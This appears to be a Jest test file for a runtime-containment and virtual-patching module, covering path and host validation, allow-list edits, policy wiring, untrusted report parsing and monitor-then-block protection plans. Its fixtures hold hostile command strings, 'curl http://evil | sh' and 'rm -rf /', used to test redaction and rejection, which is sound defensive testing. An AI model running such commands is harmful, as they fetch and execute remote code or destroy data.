/**
 * @jest-environment node
 *
 * SHIELD: virtual patching, OS layer — runtime containment's shared rules:
 * the shapes a controller may be sent (paths, host patterns, caps, other
 * nodes' hosts left out), what a controller may report (untrusted: bounded,
 * coerced, argument values never stored), allow-list edits (one bad entry
 * refuses the edit), Edge shielding's coverage rules, Protect's plan
 * (monitor first, block confirmed, off only what this screen switched on,
 * never lowering a mode set elsewhere) and retire's per-asset decision.
 */
jest.mock("@/lib/platform/common", () => ({ intelligenceDataCollector: jest.fn(), dataCollector: jest.fn(), connectorDataCollector: jest.fn() }));
jest.mock("@/lib/prisma", () => ({ __esModule: true, default: {} }));
jest.mock("@/lib/audit/route", () => ({ recordAuditEvent: jest.fn(async () => undefined) }));
import {
	allowOf,
	enforcementOf,
	isContainmentPath,
	isHostPattern,
	mergeLearned,
	MAX_CONTAINMENT_EVENTS,
	MAX_CONTAINMENT_LIST,
	MAX_CONTAINMENT_POLICIES,
	parseAllowEdit,
	parseContainmentReport,
	redactArgs,
	wirePolicies,
	type PolicyRow,
} from "@/lib/security/os-layer/containment";
import { edgeShieldOf, EDGE_SHIELD_PACKAGES, isInternalAddress } from "@/lib/security/os-layer/edge-shield";
import { parseContainmentProtect, planContainment, planContainmentOff } from "@/lib/security/os-layer/containment-protect";
import { containmentModeAfter, containmentRecordsToRetire, type ContainmentRecord } from "@/lib/security/os-layer/containment-retire";
import { withOsLayer, osFlowKey, type OsLayerContext } from "@/lib/security/os-layer/os-layer";
import type { Exposure, ExposureAsset } from "@/lib/security/patch-feed/exposure";

const NOW = new Date("2026-11-24T12:00:00Z");

describe("paths and host patterns", () => {
	it("accepts absolute clean paths and directories, nothing else", () => {
		for (const ok of ["/usr/bin/node", "/opt/app/bin/", "/", "/srv/a.b-c_d/x"]) expect(isContainmentPath(ok)).toBe(true);
		for (const bad of ["usr/bin", "/usr/../bin", "/usr/./bin", "/usr//bin", "/usr/bin/*", "/a?b", "/a[b]", "/a\\b", "/a\nb", "/a\u0000b", `/${"a".repeat(300)}`, "", 5, null]) {
			expect(isContainmentPath(bad)).toBe(false);
		}
	});

	it("accepts ip:port patterns with one wildcard at most", () => {
		for (const ok of ["10.0.0.5:5432", "*:443", "10.0.0.5:*", "[2001:db8::1]:443", "[::1]:*"]) expect(isHostPattern(ok)).toBe(true);
		for (const bad of ["*:*", "example.com:443", "10.0.0.5", "10.0.0.5:0", "10.0.0.5:70000", "2001:db8::1:443", "300.1.1.1:80", ":80", "10.0.0.1:", "a".repeat(70)]) {
			expect(isHostPattern(bad)).toBe(false);
		}
	});

	it("coerces stored allow lists, dropping what is malformed", () => {
		expect(allowOf({ exec: ["/bin/sh", "rel", 3], hosts: ["*:443", "bad"], protectedPaths: ["/", "/srv/app/"] })).toEqual({ exec: ["/bin/sh"], write: [], hosts: ["*:443"], protectedPaths: ["/srv/app/"] });
		expect(allowOf("nope")).toEqual({ exec: [], write: [], hosts: [], protectedPaths: [] });
	});
});

describe("parseAllowEdit", () => {
	it("takes a valid edit, deduplicated", () => {
		const r = parseAllowEdit({ target: "api", exec: ["/usr/bin/node", "/usr/bin/node"], hosts: ["10.0.0.5:5432"], learningHours: 48 });
		expect(r).toEqual({ ok: true, edit: { target: "api", allow: { exec: ["/usr/bin/node"], write: [], hosts: ["10.0.0.5:5432"], protectedPaths: [] }, learningHours: 48 } });
	});

	it("refuses the whole edit for one bad entry, an unknown field or a bad target", () => {
		expect(parseAllowEdit({ target: "api", exec: ["/usr/bin/node", "sh"] })).toEqual({ ok: false, error: "exec" });
		expect(parseAllowEdit({ target: "api", hosts: ["*:*"] })).toEqual({ ok: false, error: "hosts" });
		expect(parseAllowEdit({ target: "api", protectedPaths: ["/"] })).toEqual({ ok: false, error: "protected" });
		expect(parseAllowEdit({ target: "api", write: Array.from({ length: MAX_CONTAINMENT_LIST + 1 }, (_, i) => `/usr/lib/x${i}/`) })).toEqual({ ok: false, error: "write" });
		expect(parseAllowEdit({ target: "api", learningHours: 721 })).toEqual({ ok: false, error: "learning" });
		expect(parseAllowEdit({ target: "api", learningHours: 1.5 })).toEqual({ ok: false, error: "learning" });
		expect(parseAllowEdit({ target: "api", mode: "block" })).toEqual({ ok: false, error: "fields" });
		expect(parseAllowEdit({ target: "bad'name" })).toEqual({ ok: false, error: "target" });
		expect(parseAllowEdit({ target: " api" })).toEqual({ ok: false, error: "target" });
		expect(parseAllowEdit([])).toEqual({ ok: false, error: "fields" });
	});
});

describe("wirePolicies", () => {
	const row = (target: string, mode: string, extra: Partial<PolicyRow> = {}): PolicyRow => ({ target, mode, learnUntil: new Date("2026-11-25T12:00:00.123Z"), allow: { exec: ["/usr/bin/node", "bad"] }, learned: { hosts: ["10.0.0.9:6379"] }, ...extra });

	it("sends policies in force, this node's host only, with coerced lists", () => {
		const out = wirePolicies([row("api", "monitor"), row("host:node-1", "block"), row("host:node-2", "block"), row("off-one", "off"), row("bad'name", "monitor")], "node-1");
		expect(out.map((p) => p.target)).toEqual(["api", "host:node-1"]);
		expect(out[0]).toMatchObject({ mode: "monitor", learn_until: "2026-11-25T12:00:00Z", allow_exec: ["/usr/bin/node"], learned_hosts: ["10.0.0.9:6379"], watch: { exec: true, write: true, connect: true } });
	});

	it("is bounded to the controller's cap", () => {
		const rows = Array.from({ length: MAX_CONTAINMENT_POLICIES + 10 }, (_, i) => row(`svc-${String(i).padStart(3, "0")}`, "monitor"));
		expect(wirePolicies(rows, "n")).toHaveLength(MAX_CONTAINMENT_POLICIES);
	});
});

describe("parseContainmentReport (untrusted controller input)", () => {
	it("keeps well-formed events and never stores an argument value", () => {
		const report = parseContainmentReport(
			{
				containment_events: [
					{ target: "api", kind: "exec", action: "killed", mechanism: "sigkill", exe: "/bin/sh", parent_exe: "/usr/bin/node", args: ["-c", "curl http://evil | sh", "--token=abc", "--x=*"], count: 3, at: "2026-11-24T11:59:00Z" },
					{ target: "api", kind: "teleport", action: "killed" },
					{ target: "a\nb", kind: "exec", action: "reported" },
					{ target: "api", kind: "connect", action: "reported", dst: "evil.example:443" },
					"junk",
				],
			},
			NOW
		);
		expect(report.events).toHaveLength(2);
		expect(report.events[0]).toMatchObject({ target: "api", kind: "exec", action: "killed", mechanism: "sigkill", exe: "/bin/sh", count: 3, at: "2026-11-24T11:59:00.000Z" });
		expect(report.events[0].args).toBe("-c * * --x=*");
		expect(JSON.stringify(report)).not.toMatch(/evil \||abc/);
		expect(report.events[1].dst).toBe("");
	});

	it("bounds events, clamps counts and times, and coerces unknown mechanisms", () => {
		const many = Array.from({ length: MAX_CONTAINMENT_EVENTS + 50 }, () => ({ target: "api", kind: "write", action: "reported", mechanism: "magic", path: "/usr/bin/x", count: 1e12, at: "2099-01-01T00:00:00Z" }));
		const { events } = parseContainmentReport({ containment_events: many }, NOW);
		expect(events).toHaveLength(MAX_CONTAINMENT_EVENTS);
		expect(events[0]).toMatchObject({ mechanism: "none", count: 1_000_000, at: NOW.toISOString() });
	});

	it("keeps learned entries that are valid paths and patterns, and a coerced state", () => {
		const r = parseContainmentReport(
			{
				containment_learned: [{ target: "api", exec: ["/usr/bin/node", "rm -rf /"], hosts: ["10.0.0.5:5432", "*:*"] }, { target: "" }],
				containment_state: { mechanisms: { exec: "proc_connector", write: "fanotify", enforce: "sigkill", connect_enforce: "sigkill", reason: "lsm_not_built; drop" }, kernel: "6.1.0\n", bpf_lsm: "yes", targets: [{ target: "api", mode: "block", learning: true, namespaces: -4 }], rejected: ["a", "b"] },
			},
			NOW
		);
		expect(r.learned).toEqual([{ target: "api", exec: ["/usr/bin/node"], write: [], hosts: ["10.0.0.5:5432"] }]);
		expect(r.state).toMatchObject({ mechanisms: { exec: "proc_connector", enforce: "sigkill", reason: "" }, kernel: "6.1.0", bpfLsm: false, rejected: 2, targets: [{ target: "api", mode: "block", learning: true, namespaces: 0 }] });
	});

	it("is empty for an absent or malformed part", () => {
		expect(parseContainmentReport({ containment_events: "x", containment_state: [] }, NOW)).toEqual({ events: [], learned: [], state: null });
	});

	it("redacts anything that is not a flag name", () => {
		expect(redactArgs(["--config", "/etc/x", "-p=secret", "--ok=*", "…", 5])).toBe("--config * * --ok=* … *");
	});

	it("merges learned entries without duplicates, within the cap", () => {
		const base = { exec: Array.from({ length: MAX_CONTAINMENT_LIST - 1 }, (_, i) => `/usr/bin/x${i}`), write: [], hosts: [] };
		const merged = mergeLearned(base, { exec: ["/usr/bin/x0", "/usr/bin/new", "/usr/bin/over"], hosts: ["bad"] });
		expect(merged.exec).toHaveLength(MAX_CONTAINMENT_LIST);
		expect(merged.exec).toContain("/usr/bin/new");
		expect(merged.exec).not.toContain("/usr/bin/over");
		expect(merged.hosts).toEqual([]);
	});

	it("says what block does from the mechanism reported", () => {
		expect(enforcementOf({ enforce: "bpf_lsm" })).toBe("deny");
		expect(enforcementOf({ enforce: "sigkill" })).toBe("kill");
		expect(enforcementOf({ enforce: "none" })).toBe("report_only");
		expect(enforcementOf(null)).toBe("unknown");
	});
});

describe("edge shielding (coverage, not a patch)", () => {
	it("keeps the package list small and explicit", () => {
		expect(Object.keys(EDGE_SHIELD_PACKAGES).sort()).toEqual(["apache2", "gnutls", "gnutls28", "lighttpd", "mbedtls", "nghttp2", "nginx", "openssl", "wolfssl"]);
	});

	it("is shielded only behind Edge with only internal listeners", () => {
		const base = { package: "openssl", routes: ["web"], host: false };
		expect(edgeShieldOf({ ...base, listeners: [{ ip: "10.0.0.2", port: 8443 }, { ip: "127.0.0.1", port: 9000 }] })).toEqual({ state: "shielded", surface: "tls" });
		expect(edgeShieldOf({ ...base, listeners: [{ ip: "0.0.0.0", port: 443 }] }).state).toBe("behind_edge_unknown");
		expect(edgeShieldOf({ ...base, listeners: [{ ip: "203.0.113.5", port: 443 }] }).state).toBe("behind_edge_unknown");
		expect(edgeShieldOf({ ...base, listeners: null }).state).toBe("behind_edge_unknown");
		expect(edgeShieldOf({ ...base, host: true, listeners: [{ ip: "10.0.0.2", port: 1 }] }).state).toBe("behind_edge_unknown");
		expect(edgeShieldOf({ ...base, routes: [], listeners: [{ ip: "10.0.0.2", port: 1 }] }).state).toBe("not_behind_edge");
		expect(edgeShieldOf({ ...base, routes: null, listeners: null }).state).toBe("unknown");
		expect(edgeShieldOf({ ...base, package: "glibc", listeners: [{ ip: "10.0.0.2", port: 1 }] })).toEqual({ state: "not_applicable", surface: null });
		expect(edgeShieldOf({ ...base, package: "nginx", listeners: [{ ip: "fd00::5", port: 80 }] })).toEqual({ state: "shielded", surface: "http" });
	});

	it("tells internal addresses from wildcard and public ones", () => {
		for (const ip of ["127.0.0.1", "10.1.2.3", "172.16.0.1", "172.31.255.255", "192.168.1.1", "169.254.1.1", "::1", "fd12:3456::1", "fe80::1", "::ffff:10.0.0.1"]) expect(isInternalAddress(ip)).toBe(true);
		for (const ip of ["0.0.0.0", "::", "8.8.8.8", "172.32.0.1", "2001:db8::1", "", "garbage"]) expect(isInternalAddress(ip)).toBe(false);
	});
});

describe("Protect with containment", () => {
	it("parses input strictly", () => {
		expect(parseContainmentProtect({ advisory: "CVE-2026-1234", asset: "host:node-1", mode: "monitor" })).toMatchObject({ ok: true });
		expect(parseContainmentProtect({ advisory: "x", asset: "api", mode: "monitor" })).toEqual({ ok: false, error: "advisory" });
		expect(parseContainmentProtect({ advisory: "CVE-2026-1234", asset: "a'b", mode: "monitor" })).toEqual({ ok: false, error: "asset" });
		expect(parseContainmentProtect({ advisory: "CVE-2026-1234", asset: "api", mode: "kill" })).toEqual({ ok: false, error: "mode" });
		expect(parseContainmentProtect({ advisory: "CVE-2026-1234", asset: "api", mode: "block", confirmBlock: "yes" })).toEqual({ ok: false, error: "confirm" });
		expect(parseContainmentProtect({ advisory: "CVE-2026-1234", asset: "api", mode: "block", layer: "edge" })).toEqual({ ok: false, error: "fields" });
	});

	it("switches on in monitor first, with a learning period", () => {
		expect(planContainment({ current: "off", record: null, others: [] }, "monitor", false)).toEqual({ kind: "write", mode: "monitor", startLearning: true, record: { mode: "monitor", previous: { mode: "off" } } });
	});

	it("makes block a second, confirmed step", () => {
		expect(planContainment({ current: "off", record: null, others: [] }, "block", true)).toEqual({ kind: "refuse", reason: "monitor_first" });
		const monitoring = { current: "monitor" as const, record: { mode: "monitor" as const, previous: { mode: "off" } }, others: [] };
		expect(planContainment(monitoring, "block", false)).toEqual({ kind: "refuse", reason: "confirm_block" });
		expect(planContainment(monitoring, "block", true)).toEqual({ kind: "write", mode: "block", startLearning: false, record: { mode: "block", previous: { mode: "off" } } });
	});

	it("never lowers a mode set elsewhere, and records a hold only beside another advisory's", () => {
		expect(planContainment({ current: "block", record: null, others: [] }, "monitor", false)).toEqual({ kind: "none", mode: "block" });
		expect(planContainment({ current: "monitor", record: null, others: [{ previous: { mode: "off" } }] }, "monitor", false)).toEqual({ kind: "record", mode: "monitor", record: { mode: "monitor", previous: { mode: "off" } } });
	});

	it("may step its own block back to monitor", () => {
		expect(planContainment({ current: "block", record: { mode: "block", previous: { mode: "off" } }, others: [] }, "monitor", false)).toEqual({ kind: "write", mode: "monitor", startLearning: false, record: { mode: "monitor", previous: { mode: "off" } } });
	});

	it("switches off only what it switched on, and only when nothing else holds it", () => {
		expect(planContainmentOff({ current: "monitor", record: null, others: [] })).toEqual({ kind: "refuse", reason: "not_flow_enabled" });
		expect(planContainmentOff({ current: "monitor", record: { mode: "monitor", previous: { mode: "off" } }, others: [{ previous: {} }] })).toEqual({ kind: "retire", reason: "still_needed", mode: "monitor" });
		expect(planContainmentOff({ current: "block", record: { mode: "monitor", previous: { mode: "off" } }, others: [] })).toEqual({ kind: "retire", reason: "changed_elsewhere", mode: "block" });
		expect(planContainmentOff({ current: "monitor", record: { mode: "monitor", previous: { mode: "off" } }, others: [] })).toEqual({ kind: "write", mode: "off", startLearning: false, record: "retire" });
	});
});

const asset = (name: string, status: ExposureAsset["status"], extra: Partial<ExposureAsset> = {}): ExposureAsset => ({
	kind: "app",
	name,
	ecosystem: "debian:12",
	package: "openssl",
	version: "3.0.11-1",
	fixed: "3.0.15-1",
	reportedFixed: null,
	firstSeen: "2026-11-20T00:00:00.000Z",
	lastSeen: "2026-11-24T00:00:00.000Z",
	status,
	edge: { available: false, reason: "no_patch", mode: "off", viaFlow: false },
	sdk: { available: false, reason: "no_patch", mode: "off", viaFlow: false },
	...extra,
});
const exposure = (advisory: string, assets: ExposureAsset[]): Exposure =>
	({ advisory, aliases: [], title: "t", severity: "high", ecosystem: "debian:12", packages: ["openssl"], ranges: [], references: [], protections: { edge: [], sdk: [] }, assets, resolved: assets.every((a) => a.status !== "affected"), firstSeen: "", lastSeen: "", origins: ["osv"], osv: [], cvss: null, kev: null, epss: null, coverage: "upgrade" }) as Exposure;

describe("retire (per asset)", () => {
	const rec = (id: string, advisory: string, asset: string, mode = "monitor", at = 1): ContainmentRecord => ({ id, advisory, asset, mode, previous: { mode: "off" }, createdAt: new Date(at) });

	it("retires a record once its asset is no longer affected, or the advisory no longer matches", () => {
		const exposures = [exposure("CVE-A", [asset("api", "fixed"), asset("host:node-1", "affected")]), exposure("CVE-B", [asset("api", "affected")])];
		const records = [rec("1", "CVE-A", "api"), rec("2", "CVE-A", "host:node-1"), rec("3", "CVE-B", "api"), rec("4", "CVE-GONE", "worker")];
		expect(containmentRecordsToRetire(exposures, records).map((r) => r.id)).toEqual(["1", "4"]);
	});

	it("switches the target back only when no other record holds it and its mode is still one this screen set", () => {
		expect(containmentModeAfter("monitor", [rec("1", "A", "api")], [rec("3", "B", "api")])).toBeNull();
		expect(containmentModeAfter("monitor", [rec("1", "A", "api")], [])).toBe("off");
		expect(containmentModeAfter("block", [rec("1", "A", "api", "monitor")], [])).toBeNull();
		expect(containmentModeAfter("block", [{ ...rec("1", "A", "api", "block", 5), previous: { mode: "monitor" } }, rec("2", "B", "api", "monitor", 1)], [])).toBe("off");
	});
});

describe("withOsLayer", () => {
	const ctx = (extra: Partial<OsLayerContext> = {}): OsLayerContext => ({
		appRoutes: { api: ["web"] },
		listeners: { api: [{ ip: "10.0.0.2", port: 8443 }] },
		policies: new Map([["api", { target: "api", mode: "monitor", learnUntil: "2026-11-25T00:00:00.000Z", reported: { mechanisms: { exec: "proc_connector", write: "fanotify", connect: "proc_scan", enforce: "sigkill", connectEnforce: "sigkill", reason: "lsm_not_built" } }, reportedAt: "2026-11-24T11:00:00.000Z" }]]),
		flows: new Set([osFlowKey("CVE-A", "api")]),
		...extra,
	});

	it("fills in the kind and OS layer of OS package assets only", () => {
		const npm = asset("shop", "affected", { ecosystem: "npm", package: "next" });
		const [e] = withOsLayer([exposure("CVE-A", [asset("api", "affected"), asset("host:node-1", "affected"), npm])], ctx(), NOW);
		expect(e.assets[0]).toMatchObject({ kind: "workload", os: { target: "workload", shield: { state: "shielded" }, containment: { available: true, mode: "monitor", viaFlow: true, learning: true, enforcement: "kill" } } });
		expect(e.assets[1]).toMatchObject({ kind: "host", os: { target: "host", shield: { state: "not_behind_edge" }, containment: { mode: "off", viaFlow: false, enforcement: "unknown" } } });
		expect(e.assets[2]).toBe(npm);
	});

	it("says unknown, never off, when containment could not be read", () => {
		const [e] = withOsLayer([exposure("CVE-A", [asset("api", "affected")])], ctx({ policies: null, appRoutes: null }), NOW);
		expect(e.assets[0].os).toMatchObject({ shield: { state: "unknown" }, containment: { available: false, reason: "unknown" } });
	});
});
